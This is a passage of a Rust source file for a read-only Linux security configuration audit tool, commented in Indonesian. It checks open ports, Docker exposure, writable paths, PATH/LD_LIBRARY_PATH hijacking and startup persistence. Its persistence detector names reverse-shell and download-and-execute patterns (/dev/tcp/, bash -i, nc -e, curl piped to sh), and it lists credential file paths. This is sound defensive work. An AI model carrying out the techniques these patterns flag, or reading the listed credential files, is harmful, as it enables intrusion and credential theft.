//! Security Configuration Audit. Hanya membaca: tidak mengubah berkas, layanan, firewall, atau izin.
//! Temuan adalah observasi konfigurasi dengan bukti, bukan bukti malware. Perbaikan selalu manual.
use crate::{host, integrity};
use serde::Serialize;
use std::{
    collections::{BTreeMap, BTreeSet},
    fs,
    io::{Read, Write},
    net::{SocketAddr, TcpStream},
    os::unix::fs::MetadataExt,
    path::{Path, PathBuf},
    time::Duration,
};

const NOTICE: &str = "Temuan adalah observasi konfigurasi, bukan bukti malware atau penyusupan. SENTINEL tidak mengubah apa pun; setiap perbaikan perlu Anda setujui dan jalankan sendiri. Tidak ada temuan tidak berarti sistem bebas masalah.";
const EVIDENCE_CAP: usize = 14;
const TEXT_CAP: u64 = 256 * 1024;

#[derive(Clone, Debug, Serialize)]
pub struct Finding {
    pub id: &'static str,
    /// high | medium | low | info
    pub risk: &'static str,
    pub title: String,
    pub evidence: Vec<String>,
    pub limitation: &'static str,
    pub recommendation: &'static str,
}

#[derive(Debug, Serialize)]
pub struct Report {
    pub findings: Vec<Finding>,
    pub checked: Vec<&'static str>,
    pub notice: &'static str,
}

fn finding(
    id: &'static str,
    risk: &'static str,
    title: impl Into<String>,
    mut evidence: Vec<String>,
    limitation: &'static str,
    recommendation: &'static str,
) -> Finding {
    let extra = evidence.len().saturating_sub(EVIDENCE_CAP);
    evidence.truncate(EVIDENCE_CAP);
    if extra > 0 {
        evidence.push(format!("... dan {extra} bukti lain"));
    }
    Finding {
        id,
        risk,
        title: host::safe(&title.into()),
        evidence: evidence.iter().map(|line| host::safe(line)).collect(),
        limitation,
        recommendation,
    }
}

fn shown(path: &Path, home: &Path) -> String {
    match path.strip_prefix(home) {
        Ok(rest) => format!("~/{}", rest.display()),
        Err(_) => path.display().to_string(),
    }
}

// ---------- 1. port terbuka dan publikasi Docker ----------

#[derive(Debug, PartialEq, Eq)]
pub struct Listener {
    pub port: u16,
    pub local: bool,
    pub wildcard: bool,
    pub tcp: bool,
    pub inode: u64,
}

/// Mengurai `/proc/net/{tcp,tcp6,udp,udp6}`. TCP: state 0A; UDP: state 07 tanpa peer.
pub fn parse_listeners(text: &str, tcp: bool) -> Vec<Listener> {
    let mut out = Vec::new();
    for line in text.lines().skip(1) {
        let f: Vec<&str> = line.split_whitespace().collect();
        if f.len() < 10 || f[3] != if tcp { "0A" } else { "07" } {
            continue;
        }
        let Some((addr, port)) = f[1].split_once(':') else {
            continue;
        };
        let (Ok(port), Ok(inode)) = (u16::from_str_radix(port, 16), f[9].parse()) else {
            continue;
        };
        let upper = addr.to_ascii_uppercase();
        let (local, wildcard) = match upper.len() {
            8 => (upper.ends_with("7F"), upper == "00000000"),
            32 => (
                upper == "00000000000000000000000001000000"
                    || (upper.starts_with("0000000000000000FFFF0000") && upper.ends_with("7F")),
                upper.bytes().all(|b| b == b'0'),
            ),
            _ => continue,
        };
        out.push(Listener {
            port,
            local,
            wildcard,
            tcp,
            inode,
        });
    }
    out
}

/// Argumen `docker-proxy` (cmdline dipisah NUL) -> (host-ip, port, proto).
pub fn docker_publish(cmdline: &str) -> Option<(String, u16, String)> {
    let args: Vec<&str> = cmdline.split('\0').collect();
    if !args.first().is_some_and(|a| a.ends_with("docker-proxy")) {
        return None;
    }
    let value = |flag: &str| {
        args.iter()
            .position(|a| *a == flag)
            .and_then(|i| args.get(i + 1))
            .copied()
    };
    Some((
        value("-host-ip")?.to_owned(),
        value("-host-port")?.parse().ok()?,
        value("-proto").unwrap_or("tcp").to_owned(),
    ))
}

pub(crate) type Published = Vec<(String, u16, String)>;

pub(crate) fn process_names() -> (BTreeMap<u64, String>, Published, usize) {
    let mut sockets = BTreeMap::new();
    let mut docker = Vec::new();
    let mut unreadable = 0;
    for entry in fs::read_dir("/proc").into_iter().flatten().flatten() {
        let name = entry.file_name().to_string_lossy().into_owned();
        if !name.bytes().all(|b| b.is_ascii_digit()) {
            continue;
        }
        let dir = entry.path();
        if let Ok(mut file) = fs::File::open(dir.join("cmdline")) {
            let mut raw = String::new();
            let _ = (&mut file).take(4096).read_to_string(&mut raw);
            if let Some(found) = docker_publish(&raw) {
                docker.push(found);
            }
        }
        let comm = fs::read_to_string(dir.join("comm")).unwrap_or_default();
        match fs::read_dir(dir.join("fd")) {
            Ok(fds) => {
                for fd in fds.flatten() {
                    if let Ok(target) = fs::read_link(fd.path())
                        && let Some(inode) = target
                            .to_string_lossy()
                            .strip_prefix("socket:[")
                            .and_then(|s| s.strip_suffix(']'))
                            .and_then(|s| s.parse().ok())
                    {
                        sockets.insert(inode, format!("{} (pid {name})", comm.trim()));
                    }
                }
            }
            Err(_) => unreadable += 1,
        }
    }
    (sockets, docker, unreadable)
}

/// GET singkat ke loopback. Mengembalikan kode status HTTP jika ada jawaban HTTP.
fn http_status(port: u16, path: &str) -> Option<u16> {
    let address = SocketAddr::from(([127, 0, 0, 1], port));
    let mut stream = TcpStream::connect_timeout(&address, Duration::from_millis(800)).ok()?;
    stream
        .set_read_timeout(Some(Duration::from_millis(1500)))
        .ok()?;
    stream
        .set_write_timeout(Some(Duration::from_millis(800)))
        .ok()?;
    write!(stream, "GET {path} HTTP/1.0\r\nHost: localhost\r\nUser-Agent: sentinel-audit\r\nConnection: close\r\n\r\n").ok()?;
    let mut head = [0u8; 32];
    let n = stream.read(&mut head).ok()?;
    let line = std::str::from_utf8(&head[..n]).ok()?;
    line.strip_prefix("HTTP/1.")?.get(2..5)?.parse().ok()
}

const NON_HTTP_PORTS: &[u16] = &[22, 25, 53, 111, 139, 445, 631, 3306, 5432, 6379, 27017];

fn network_findings(out: &mut Vec<Finding>) {
    let mut listeners = Vec::new();
    for (file, tcp) in [
        ("tcp", true),
        ("tcp6", true),
        ("udp", false),
        ("udp6", false),
    ] {
        if let Ok(text) = fs::read_to_string(format!("/proc/net/{file}")) {
            listeners.extend(parse_listeners(&text, tcp));
        }
    }
    let (owners, docker, unreadable) = process_names();
    let docker_ports: BTreeSet<u16> = docker.iter().map(|d| d.1).collect();
    let mut tcp_exposed: BTreeMap<String, BTreeSet<u16>> = BTreeMap::new();
    let mut udp_exposed: BTreeMap<String, BTreeSet<u16>> = BTreeMap::new();
    for l in listeners
        .iter()
        .filter(|l| !l.local && !docker_ports.contains(&l.port))
    {
        let who = owners
            .get(&l.inode)
            .cloned()
            .unwrap_or_else(|| "proses tidak terlihat".into());
        let target = if l.tcp {
            &mut tcp_exposed
        } else {
            &mut udp_exposed
        };
        target.entry(who).or_default().insert(l.port);
    }
    let group = |map: BTreeMap<String, BTreeSet<u16>>, proto: &str| -> Vec<String> {
        map.into_iter()
            .map(|(who, ports)| {
                let list = ports
                    .iter()
                    .take(8)
                    .map(u16::to_string)
                    .collect::<Vec<_>>()
                    .join(", ");
                let more = ports.len().saturating_sub(8);
                format!(
                    "{who}: {proto} {list}{}",
                    if more > 0 {
                        format!(" (+{more} lain)")
                    } else {
                        String::new()
                    }
                )
            })
            .collect()
    };
    let (tcp_exposed, udp_exposed) = (group(tcp_exposed, "tcp"), group(udp_exposed, "udp"));
    if !tcp_exposed.is_empty() {
        out.push(finding(
            "open_port_tcp",
            "medium",
            format!("{} proses mendengarkan TCP di luar loopback", tcp_exposed.len()),
            tcp_exposed,
            "Dibaca dari /proc/net; atribusi proses hanya untuk proses yang boleh Anda baca. Firewall (firewalld) tidak dievaluasi, jadi keterjangkauan dari LAN tidak terbukti.",
            "Pastikan layanan memang perlu diakses jaringan. Jika tidak, ikat ke 127.0.0.1 pada konfigurasi layanan.",
        ));
    }
    if !udp_exposed.is_empty() {
        out.push(finding(
            "open_port_udp",
            "low",
            format!("{} proses mengikat UDP di luar loopback", udp_exposed.len()),
            udp_exposed,
            "UDP sering dipakai penemuan layanan (mDNS, LLMNR, WS-Discovery) yang normal pada desktop.",
            "Tinjau apakah layanan penemuan itu diperlukan; nonaktifkan yang tidak dipakai.",
        ));
    }
    let exposed_docker: Vec<String> = docker
        .iter()
        .filter(|(ip, ..)| ip == "0.0.0.0" || ip == "::" || ip.is_empty())
        .map(|(ip, port, proto)| format!("{port}/{proto} dipublikasikan di {ip} oleh docker-proxy"))
        .collect::<BTreeSet<_>>()
        .into_iter()
        .collect();
    if !exposed_docker.is_empty() {
        out.push(finding(
            "docker_published",
            "medium",
            format!("{} port Docker dipublikasikan ke semua antarmuka", exposed_docker.len()),
            exposed_docker,
            "Dideteksi dari argumen proses docker-proxy; port yang diteruskan lewat aturan nftables tanpa proxy tidak terlihat. Keterjangkauan dari LAN bergantung pada zona firewalld.",
            "Ubah pemetaan `ports:` di Compose menjadi `127.0.0.1:HOST:CONTAINER` bila akses LAN tidak diperlukan, lalu buat ulang container (volume tidak terhapus).",
        ));
    }
    // API HTTP tanpa autentikasi: hanya port terpublikasi/terpapar, atau milik proses Anda sendiri.
    let mut open_api = Vec::new();
    let mut worst = "low";
    let mut seen = BTreeSet::new();
    for l in listeners
        .iter()
        .filter(|l| l.tcp && !NON_HTTP_PORTS.contains(&l.port))
    {
        let exposed = !l.local;
        if !(exposed || owners.contains_key(&l.inode))
            || (!l.wildcard && !l.local)
            || !seen.insert(l.port)
        {
            continue;
        }
        for path in ["/", "/api/config"] {
            if let Some(code @ 200..=299) = http_status(l.port, path) {
                open_api.push(format!(
                    "port {} GET {path} -> HTTP {code} tanpa kredensial{}",
                    l.port,
                    if exposed {
                        " (terpapar di luar loopback)"
                    } else {
                        ""
                    }
                ));
                if exposed {
                    worst = "medium"
                }
            }
        }
    }
    if !open_api.is_empty() {
        out.push(finding(
            "unauthenticated_http",
            worst,
            "Layanan HTTP lokal menjawab tanpa kredensial",
            open_api,
            "Hanya GET / dan /api/config. Jawaban 2xx pada halaman publik atau UI statis bukan bukti API bermasalah; endpoint lain tidak diuji.",
            "Aktifkan autentikasi pada layanan jika menyimpan data atau kunci, dan batasi akses jaringan ke loopback.",
        ));
    }
    if unreadable > 0 && !docker.is_empty() || unreadable > 40 {
        // diungkapkan lewat batas deteksi di atas; tidak ada temuan terpisah
    }
}

// ---------- 2. izin tulis berlebih ----------

fn is_system_group(gid: u32, my_gid: u32) -> bool {
    gid == 0 || gid == my_gid
}

/// Berkas/direktori yang dapat ditulis dunia atau grup asing di bawah `scopes` (path, kedalaman).
pub fn writable_entries(
    scopes: &[(PathBuf, usize)],
    my_gid: u32,
    cap: usize,
) -> Vec<(bool, u32, PathBuf)> {
    let mut out = Vec::new();
    let mut visited = 0usize;
    for (root, depth) in scopes {
        for entry in walkdir::WalkDir::new(root)
            .follow_links(false)
            .max_depth(*depth)
            .into_iter()
            .flatten()
        {
            visited += 1;
            if visited > 30_000 || out.len() >= cap {
                return out;
            }
            let Ok(meta) = fs::symlink_metadata(entry.path()) else {
                continue;
            };
            if meta.is_symlink() {
                continue;
            }
            let mode = meta.mode();
            let sticky_dir = meta.is_dir() && mode & 0o1000 != 0;
            if mode & 0o002 != 0 && !sticky_dir {
                out.push((true, mode & 0o7777, entry.path().to_owned()));
            } else if mode & 0o020 != 0 && !is_system_group(meta.gid(), my_gid) {
                out.push((false, mode & 0o7777, entry.path().to_owned()));
            }
        }
    }
    out
}

fn permission_findings(home: &Path, out: &mut Vec<Finding>) {
    let my_gid = unsafe { libc::getgid() };
    let mut scopes: Vec<(PathBuf, usize)> = [
        ".local/bin",
        ".cargo/bin",
        "bin",
        ".npm-global/bin",
        ".local/lib/ollama",
    ]
    .iter()
    .map(|p| (home.join(p), 3))
    .collect();
    scopes.push((home.join(".npm-global/lib/node_modules"), 4));
    scopes.extend(["/usr/local/bin", "/usr/local/lib/ollama"].map(|p| (PathBuf::from(p), 2)));
    for exe in integrity::service_executables(home) {
        scopes.push((exe.clone(), 0));
        if let Some(parent) = exe.parent() {
            scopes.push((parent.to_owned(), 0));
        }
    }
    let found = writable_entries(&scopes, my_gid, 60);
    let world: Vec<String> = found
        .iter()
        .filter(|e| e.0)
        .map(|e| format!("{:o} {}", e.1, shown(&e.2, home)))
        .collect();
    let group: Vec<String> = found
        .iter()
        .filter(|e| !e.0)
        .map(|e| format!("{:o} {}", e.1, shown(&e.2, home)))
        .collect();
    if !world.is_empty() {
        out.push(finding(
            "world_writable",
            "high",
            format!("{} berkas atau direktori dapat ditulis semua pengguna", world.len()),
            world,
            "Hanya direktori yang dipantau (bin, pustaka layanan, executable unit systemd); bukan seluruh disk. Paket pihak ketiga (npm) sering memasang mode longgar tanpa niat jahat.",
            "Tinjau asal berkas. Setelah yakin aman, kurangi izin secara manual (mis. chmod o-w) pada berkas itu saja.",
        ));
    }
    if !group.is_empty() {
        out.push(finding(
            "group_writable",
            "medium",
            format!("{} berkas atau direktori dapat ditulis grup selain grup utama atau root", group.len()),
            group,
            "Anggota grup tersebut tidak dienumerasi; risikonya bergantung pada siapa saja yang ada di grup.",
            "Pastikan grup itu hanya berisi akun tepercaya, atau kurangi izin tulis grup.",
        ));
    }
}

// ---------- 3. PATH dan LD_LIBRARY_PATH ----------

const SYSTEM_DIRS: &[&str] = &[
    "/usr/bin",
    "/usr/sbin",
    "/bin",
    "/sbin",
    "/usr/local/bin",
    "/usr/local/sbin",
];

/// Masalah pada satu nilai PATH. `home` dipakai untuk menandai entri yang dapat ditulis pengguna.
pub fn path_issues(path: &str, home: &Path) -> Vec<(&'static str, String)> {
    let mut issues = Vec::new();
    let mut before_system = true;
    let mut shadow = BTreeSet::new();
    let entries: Vec<&str> = path.split(':').collect();
    for (index, entry) in entries.iter().enumerate() {
        if entry.is_empty() || *entry == "." || !entry.starts_with('/') {
            issues.push((
                "high",
                format!(
                    "entri relatif/kosong #{index} ('{entry}') berarti direktori kerja ikut dicari"
                ),
            ));
            continue;
        }
        if SYSTEM_DIRS.contains(entry) {
            before_system = false;
        }
        if let Ok(meta) = fs::metadata(entry) {
            let mode = meta.mode();
            if mode & 0o002 != 0 && mode & 0o1000 == 0 {
                issues.push((
                    "high",
                    format!("{entry} dapat ditulis semua pengguna ({:o})", mode & 0o7777),
                ));
            } else if mode & 0o020 != 0
                && meta.gid() != 0
                && meta.gid() != unsafe { libc::getgid() }
            {
                issues.push((
                    "medium",
                    format!("{entry} dapat ditulis grup asing ({:o})", mode & 0o7777),
                ));
            }
            if before_system && Path::new(entry).starts_with(home) {
                for item in fs::read_dir(entry)
                    .into_iter()
                    .flatten()
                    .flatten()
                    .take(2000)
                {
                    let name = item.file_name();
                    if SYSTEM_DIRS
                        .iter()
                        .any(|d| Path::new(d).join(&name).exists())
                    {
                        shadow.insert(format!("{}", name.to_string_lossy()));
                    }
                }
            }
        }
    }
    let user_first: Vec<&str> = entries
        .iter()
        .copied()
        .take_while(|e| !SYSTEM_DIRS.contains(e) && Path::new(e).starts_with(home))
        .collect();
    if !user_first.is_empty() {
        issues.push((
            "low",
            format!(
                "{} direktori milik pengguna mendahului direktori sistem di PATH ({})",
                user_first.len(),
                user_first
                    .iter()
                    .map(|e| shown(Path::new(e), home))
                    .collect::<Vec<_>>()
                    .join(", ")
            ),
        ));
    }
    if !shadow.is_empty() {
        issues.push((
            "low",
            format!(
                "nama berikut juga ada di direktori sistem dan dibayangi: {}",
                shadow.into_iter().take(12).collect::<Vec<_>>().join(", ")
            ),
        ));
    }
    issues
}

fn max_risk(items: &[(&'static str, String)]) -> &'static str {
    ["high", "medium", "low", "info"]
        .into_iter()
        .find(|r| items.iter().any(|i| i.0 == *r))
        .unwrap_or("info")
}

/// PATH pada Environment= unit systemd -> (User=, entri PATH).
pub fn unit_path(text: &str) -> (Option<String>, Option<String>) {
    let (mut user, mut path) = (None, None);
    for line in text.lines().map(str::trim) {
        if let Some(v) = line.strip_prefix("User=") {
            user = Some(v.trim().to_owned());
        }
        if let Some(v) = line.strip_prefix("Environment=") {
            for token in v.split('"').chain(v.split_whitespace()) {
                if let Some(p) = token.strip_prefix("PATH=") {
                    path = Some(p.to_owned());
                }
            }
        }
    }
    (user, path)
}

fn path_findings(home: &Path, out: &mut Vec<Finding>) {
    let mut evidence = Vec::new();
    let mut items = Vec::new();
    if let Ok(path) = std::env::var("PATH") {
        let issues = path_issues(&path, home);
        evidence.extend(issues.iter().map(|i| format!("PATH proses ini: {}", i.1)));
        items.extend(issues);
    }
    // PATH di unit sistem: unit non-root yang memuat direktori home pengguna.
    for dir in [PathBuf::from("/etc/systemd/system")] {
        for entry in fs::read_dir(&dir).into_iter().flatten().flatten() {
            let path = entry.path();
            let name = entry.file_name().to_string_lossy().into_owned();
            let mut text = String::new();
            if name.ends_with(".service") {
                text += &fs::read_to_string(&path).unwrap_or_default();
                for conf in fs::read_dir(dir.join(format!("{name}.d")))
                    .into_iter()
                    .flatten()
                    .flatten()
                {
                    text += &fs::read_to_string(conf.path()).unwrap_or_default();
                }
            }
            if let (user, Some(p)) = unit_path(&text) {
                let in_home = p
                    .split(':')
                    .filter(|e| Path::new(e).starts_with(home))
                    .count();
                if in_home > 0 {
                    let risk = if user.as_deref().is_none_or(|u| u == "root") {
                        "medium"
                    } else {
                        "low"
                    };
                    evidence.push(format!(
                        "{name}: {in_home} entri PATH berada di HOME pengguna (User={})",
                        user.as_deref().unwrap_or("root")
                    ));
                    items.push((risk, name));
                }
            }
        }
    }
    if !evidence.is_empty() {
        out.push(finding(
            "path_hijack",
            max_risk(&items),
            "Risiko pembajakan PATH",
            evidence,
            "PATH yang dinilai adalah milik proses SENTINEL yang menjalankan audit dan unit di /etc/systemd/system; PATH shell lain dapat berbeda. Direktori milik pengguna di depan PATH normal pada banyak setup dan hanya berbahaya bila pengguna itu sudah dikuasai.",
            "Letakkan direktori sistem lebih dulu, hapus entri ganda/relatif, dan beri unit layanan PATH minimal.",
        ));
    }
}

/// Masalah pada satu nilai LD_LIBRARY_PATH.
pub fn ld_issues(value: &str, home: &Path) -> Vec<(&'static str, String)> {
    let mut issues = Vec::new();
    for entry in value.split(':') {
        if entry.is_empty() || entry == "." || !entry.starts_with('/') {
            issues.push((
                "high",
                format!("entri relatif/kosong ('{entry}') mencari pustaka di direktori kerja"),
            ));
            continue;
        }
        let Ok(meta) = fs::metadata(entry) else {
            continue;
        };
        if meta.mode() & 0o002 != 0 {
            issues.push((
                "high",
                format!(
                    "{} dapat ditulis semua pengguna",
                    shown(Path::new(entry), home)
                ),
            ));
        }
        let mut shadow = Vec::new();
        for item in fs::read_dir(entry)
            .into_iter()
            .flatten()
            .flatten()
            .take(500)
        {
            let name = item.file_name().to_string_lossy().into_owned();
            if name.contains(".so")
                && ["/usr/lib64", "/usr/lib", "/lib64"]
                    .iter()
                    .any(|d| Path::new(d).join(&name).exists())
            {
                shadow.push(name);
            }
        }
        if !shadow.is_empty() {
            issues.push((
                "medium",
                format!(
                    "{} memuat pustaka bernama sama dengan pustaka sistem (membayangi): {}",
                    shown(Path::new(entry), home),
                    shadow.join(", ")
                ),
            ));
        }
        if Path::new(entry).starts_with(home) {
            issues.push((
                "low",
                format!(
                    "{} berada di HOME dan dapat ditulis proses milik pengguna",
                    shown(Path::new(entry), home)
                ),
            ));
        }
    }
    issues
}

fn ld_findings(home: &Path, out: &mut Vec<Finding>) {
    let uid = host::uid();
    let mut values: BTreeMap<String, usize> = BTreeMap::new();
    for entry in fs::read_dir("/proc")
        .into_iter()
        .flatten()
        .flatten()
        .take(4000)
    {
        let dir = entry.path();
        if fs::metadata(&dir).is_ok_and(|m| m.uid() != uid) {
            continue;
        }
        let mut raw = Vec::new();
        if let Ok(file) = fs::File::open(dir.join("environ")) {
            let _ = file.take(256 * 1024).read_to_end(&mut raw);
        }
        for var in raw.split(|b| *b == 0) {
            if let Some(v) = var.strip_prefix(b"LD_LIBRARY_PATH=")
                && !v.is_empty()
            {
                *values
                    .entry(String::from_utf8_lossy(v).into_owned())
                    .or_default() += 1;
            }
        }
    }
    let mut evidence = Vec::new();
    let mut items = Vec::new();
    for (value, count) in &values {
        evidence.push(format!(
            "{count} proses Anda mewarisi LD_LIBRARY_PATH={}",
            value.replace(home.to_string_lossy().as_ref(), "~")
        ));
        let issues = ld_issues(value, home);
        evidence.extend(issues.iter().map(|i| i.1.clone()));
        items.extend(issues);
    }
    if fs::metadata("/etc/ld.so.preload").is_ok_and(|m| m.len() > 0) {
        evidence.push("/etc/ld.so.preload ada dan tidak kosong".into());
        items.push(("high", String::new()));
    }
    if !values.is_empty() || !items.is_empty() {
        let risk = if items.is_empty() {
            "low"
        } else {
            max_risk(&items)
        };
        out.push(finding(
            "ld_library_path",
            risk,
            "Risiko pembajakan LD_LIBRARY_PATH",
            evidence,
            "Hanya proses milik pengguna yang environ-nya boleh dibaca; unit sistem dan root tidak terlihat. glibc mengabaikan variabel ini untuk program setuid, sehingga ini bukan jalur eskalasi ke root.",
            "Atur LD_LIBRARY_PATH hanya pada perintah yang membutuhkannya (mis. `LD_LIBRARY_PATH=... aplikasi`), bukan di rc shell.",
        ));
    }
}

// ---------- 4. startup redundan dan persistensi mencurigakan ----------

fn exec_start(text: &str) -> Option<String> {
    let line = text
        .lines()
        .map(str::trim)
        .find_map(|l| l.strip_prefix("ExecStart="))?;
    let first = line
        .split_whitespace()
        .next()?
        .trim_start_matches(['@', '-', ':', '+', '!']);
    Path::new(first)
        .file_name()
        .map(|n| n.to_string_lossy().into_owned())
}

/// Baris rc/autostart yang meluncurkan proses latar belakang -> (nomor baris, nama executable).
pub fn shell_launches(text: &str) -> Vec<(usize, String)> {
    let mut out = Vec::new();
    for (index, line) in text.lines().enumerate() {
        let line = line.trim();
        if line.starts_with('#')
            || !(line.contains("nohup ") || line.starts_with("exec-once") || line.ends_with('&'))
        {
            continue;
        }
        for token in line.split(|c: char| c.is_whitespace() || c == '=' || c == '"' || c == '\'') {
            if let Some(name) = Path::new(token)
                .file_name()
                .map(|n| n.to_string_lossy().into_owned())
                && name.len() >= 4
                && ![
                    "nohup",
                    "bash",
                    "exec-once",
                    "systemctl",
                    "python3",
                    "dbus-launch",
                ]
                .contains(&name.as_str())
            {
                out.push((index + 1, name));
            }
        }
    }
    out
}

const BAD_PATTERNS: &[&str] = &["/dev/tcp/", "LD_PRELOAD=", "bash -i >&", "nc -e", "ncat -e"];

/// Pola persistensi yang lazim dipakai penyerang. Heuristik: banyak skrip sah memakai pola yang sama.
pub fn persistence_hits(text: &str) -> Vec<(usize, &'static str)> {
    let mut out = Vec::new();
    for (index, raw) in text.lines().enumerate() {
        let line = raw.trim();
        if line.starts_with('#') {
            continue;
        }
        let pipe = line.contains("| sh")
            || line.contains("|sh")
            || line.contains("| bash")
            || line.contains("|bash");
        let reason = if (line.contains("curl ") || line.contains("wget ")) && pipe {
            Some("unduh lalu eksekusi (curl/wget ke shell)")
        } else if (line.contains("base64 -d") || line.contains("base64 --decode"))
            && (pipe || line.contains("eval"))
        {
            Some("payload base64 dieksekusi")
        } else if BAD_PATTERNS.iter().any(|p| line.contains(p)) {
            Some("pola reverse shell atau LD_PRELOAD")
        } else if (line.starts_with("Exec")
            || line.starts_with("exec-once")
            || line.contains("nohup "))
            && [
                "=/tmp/",
                "=/var/tmp/",
                "=/dev/shm/",
                " /tmp/",
                " /var/tmp/",
                " /dev/shm/",
            ]
            .iter()
            .any(|p| line.contains(p))
        {
            Some("dijalankan dari direktori sementara")
        } else {
            None
        };
        if let Some(reason) = reason {
            out.push((index + 1, reason));
        }
    }
    out
}

fn read_text(path: &Path) -> Option<String> {
    let meta = fs::symlink_metadata(path).ok()?;
    if !meta.is_file() || meta.len() > TEXT_CAP {
        return None;
    }
    fs::read_to_string(path).ok()
}

fn startup_files(home: &Path) -> Vec<PathBuf> {
    let mut files: Vec<PathBuf> = [
        ".bashrc",
        ".bash_profile",
        ".bashrc_custom",
        ".profile",
        ".zshrc",
        ".zprofile",
        ".xprofile",
        ".config/fish/config.fish",
    ]
    .iter()
    .map(|p| home.join(p))
    .collect();
    for (dir, depth) in [
        (home.join(".config/autostart"), 1),
        (home.join(".config/systemd/user"), 1),
        (home.join(".config/environment.d"), 1),
        (home.join(".config/hypr"), 3),
        (home.join(".config/ml4w/scripts"), 2),
        (PathBuf::from("/etc/profile.d"), 1),
        (PathBuf::from("/etc/systemd/system"), 2),
        (PathBuf::from("/etc/cron.d"), 1),
    ] {
        files.extend(
            walkdir::WalkDir::new(dir)
                .max_depth(depth)
                .into_iter()
                .flatten()
                .filter(|e| e.file_type().is_file())
                .map(|e| e.into_path())
                .take(300),
        );
    }
    files
}

/// Executable absolut pada `ExecStart=` pertama (tanpa awalan `-@:+!`), jika jalurnya tidak ada.
pub fn missing_exec(text: &str, home: &Path) -> Option<PathBuf> {
    let line = text
        .lines()
        .map(str::trim)
        .find_map(|l| l.strip_prefix("ExecStart="))?;
    let first = line
        .split_whitespace()
        .next()?
        .trim_start_matches(['@', '-', ':', '+', '!']);
    let path = PathBuf::from(first.replace("%h", &home.to_string_lossy()));
    (path.is_absolute() && fs::symlink_metadata(&path).is_err()).then_some(path)
}

fn missing_exec_findings(home: &Path, out: &mut Vec<Finding>) {
    let mut evidence = Vec::new();
    for dir in [
        home.join(".config/systemd/user"),
        PathBuf::from("/etc/systemd/system"),
    ] {
        for entry in fs::read_dir(&dir).into_iter().flatten().flatten() {
            let name = entry.file_name().to_string_lossy().into_owned();
            if name.ends_with(".service")
                && let Some(text) = read_text(&entry.path())
                && let Some(path) = missing_exec(&text, home)
            {
                evidence.push(format!(
                    "{name}: ExecStart merujuk {} yang tidak ada",
                    shown(&path, home)
                ));
            }
        }
    }
    if !evidence.is_empty() {
        evidence.sort();
        out.push(finding(
            "missing_executable",
            "low",
            format!("{} unit systemd merujuk executable yang tidak tersedia", evidence.len()),
            evidence,
            "Hanya ExecStart= pertama berjalur absolut pada unit pengguna dan /etc/systemd/system; unit paket RPM di /usr/lib tidak diperiksa. Unit yang dinonaktifkan juga terdaftar.",
            "Hapus atau nonaktifkan unit yatim secara manual. Unit yang merujuk berkas hilang gagal dimulai, dan jalur kosong dapat diisi program lain.",
        ));
    }
}

fn startup_findings(home: &Path, out: &mut Vec<Finding>) {
    let mut units = BTreeMap::new();
    for dir in [
        home.join(".config/systemd/user"),
        PathBuf::from("/etc/systemd/system"),
    ] {
        for entry in fs::read_dir(&dir).into_iter().flatten().flatten() {
            let name = entry.file_name().to_string_lossy().into_owned();
            if name.ends_with(".service")
                && let Some(exe) = read_text(&entry.path()).and_then(|t| exec_start(&t))
                && exe.len() >= 4
            {
                units.insert(exe, name);
            }
        }
    }
    let (mut redundant, mut suspicious) = (BTreeSet::new(), Vec::new());
    for file in startup_files(home) {
        let Some(text) = read_text(&file) else {
            continue;
        };
        for (line, name) in shell_launches(&text) {
            if let Some(unit) = units.get(&name) {
                redundant.insert(format!(
                    "{}:{line} meluncurkan '{name}' yang juga dijalankan unit {unit}",
                    shown(&file, home)
                ));
            }
        }
        for (line, reason) in persistence_hits(&text) {
            suspicious.push(format!("{}:{line} {reason}", shown(&file, home)));
        }
    }
    if !redundant.is_empty() {
        out.push(finding(
            "redundant_startup",
            "low",
            "Program yang sama dijalankan oleh unit systemd dan skrip shell/autostart",
            redundant.into_iter().collect(),
            "Pencocokan memakai nama executable pada baris peluncuran latar belakang; false positive mungkin jika nama sama tetapi tujuannya berbeda.",
            "Pertahankan satu mekanisme (disarankan systemd) dan hapus peluncuran dari rc shell/autostart secara manual.",
        ));
    }
    if !suspicious.is_empty() {
        out.push(finding(
            "suspicious_persistence",
            "medium",
            "Pola persistensi yang perlu ditinjau",
            suspicious,
            "Heuristik pola teks pada berkas startup yang dipantau. Skrip instalasi sah (mis. `curl ... | sh`) cocok dengan pola ini; isi baris sengaja tidak ditampilkan agar rahasia tidak bocor.",
            "Buka baris yang disebut dan pastikan Anda yang menulisnya atau mengenal sumbernya. Jangan hapus tanpa memahami fungsinya.",
        ));
    }
}

// ---------- 5. izin berkas rahasia, hak akses pengguna, integritas ----------

const SECRET_FILES: &[&str] = &[
    ".ssh",
    ".hermes/.env",
    ".hermes/auth.json",
    ".openconnector/oc.env",
    "LibreChat/.env",
    "open-notebook/.env",
    ".codex/auth.json",
    ".docker/config.json",
    ".netrc",
    ".aws/credentials",
    ".config/gh/hosts.yml",
    ".pgpass",
    ".local/share/opencode/auth.json",
    ".config/opencode/opencode.jsonc",
    ".claude/.credentials.json",
];

/// Berkas rahasia dengan izin grup/dunia -> (risiko, deskripsi). Isi berkas tidak pernah dibaca.
pub fn secret_permissions(home: &Path) -> Vec<(&'static str, String)> {
    let home_closed = fs::metadata(home).is_ok_and(|m| m.mode() & 0o077 == 0);
    let mut out = Vec::new();
    let mut check = |path: PathBuf, private_key: bool| {
        let Ok(meta) = fs::symlink_metadata(&path) else {
            return;
        };
        if meta.is_symlink() {
            return;
        }
        let bits = meta.mode() & 0o7777;
        if bits & 0o077 == 0 || (meta.is_dir() && bits & 0o022 == 0 && !private_key) {
            return;
        }
        let risk = if home_closed && !private_key {
            "low"
        } else {
            "medium"
        };
        let note = if home_closed {
            "; HOME bermode tertutup membatasi pengguna lain"
        } else {
            ""
        };
        out.push((
            if private_key && bits & 0o044 != 0 {
                "high"
            } else {
                risk
            },
            format!("{:o} {}{note}", bits, shown(&path, home)),
        ));
    };
    for name in SECRET_FILES {
        let path = home.join(name);
        if path.is_dir() {
            for item in fs::read_dir(&path).into_iter().flatten().flatten().take(60) {
                let n = item.file_name().to_string_lossy().into_owned();
                if n.starts_with("id_") && !n.ends_with(".pub") {
                    check(item.path(), true);
                }
            }
            continue;
        }
        check(path, false);
    }
    if let Ok(meta) = fs::metadata(home)
        && meta.mode() & 0o002 != 0
    {
        out.push((
            "high",
            format!(
                "HOME dapat ditulis semua pengguna ({:o})",
                meta.mode() & 0o7777
            ),
        ));
    }
    out
}

fn group_names() -> Vec<String> {
    let count = unsafe { libc::getgroups(0, std::ptr::null_mut()) };
    let mut gids = vec![0 as libc::gid_t; count.max(0) as usize];
